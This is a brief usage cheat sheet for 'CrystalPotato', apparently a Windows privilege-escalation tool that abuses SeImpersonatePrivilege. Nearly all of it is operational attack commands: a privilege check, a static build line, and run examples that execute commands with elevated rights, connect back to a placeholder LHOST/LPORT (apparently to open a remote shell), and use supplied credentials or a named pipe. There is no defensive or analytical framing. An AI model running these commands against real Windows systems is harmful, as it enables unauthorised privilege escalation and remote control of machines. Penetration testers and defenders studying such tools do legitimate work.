# CrystalPotato — syntax quickref

Priv: 🟠 SeImpersonatePrivilege · See `README.md` for the flag table.

Check first:
```cmd
whoami /priv | findstr /i SeImpersonate
```

Build (easiest = Windows + Crystal install, or grab the author's release binary):
```sh
crystal build CrystalPotato.cr -o CrystalPotato.exe --release --static
```

Run:
```cmd
CrystalPotato.exe -c "whoami"
CrystalPotato.exe -H LHOST -P LPORT
CrystalPotato.exe -u USER -pw PASS
CrystalPotato.exe -c "cmd.exe" -p MyPipe -dd
```
